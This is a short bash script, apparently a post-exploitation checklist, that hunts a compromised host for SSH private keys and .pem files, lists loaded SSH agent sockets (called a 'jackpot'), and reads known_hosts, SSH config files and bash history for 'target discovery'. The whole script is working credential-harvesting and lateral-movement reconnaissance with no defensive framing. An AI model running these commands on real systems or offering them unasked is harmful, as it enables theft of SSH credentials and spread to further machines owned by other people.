#!/usr/bin/env bash
# Find private keys
find / -name "id_rsa" -o -name "id_ed25519" -o -name "id_ecdsa" 2>/dev/null
find /home -name "*.pem" 2>/dev/null
find /root -name "id_*" 2>/dev/null

# Check SSH agent sockets (jackpot — keys loaded without needing the file)
ls -la /tmp/ssh-*/agent.*
echo $SSH_AUTH_SOCK

# Check known_hosts for target discovery
cat /home/*/.ssh/known_hosts
cat /root/.ssh/known_hosts

# Check SSH config for configured hosts
cat /home/*/.ssh/config
cat /root/.ssh/config

# Check bash history for SSH commands
grep -h "ssh " /home/*/.bash_history /root/.bash_history 2>/dev/null
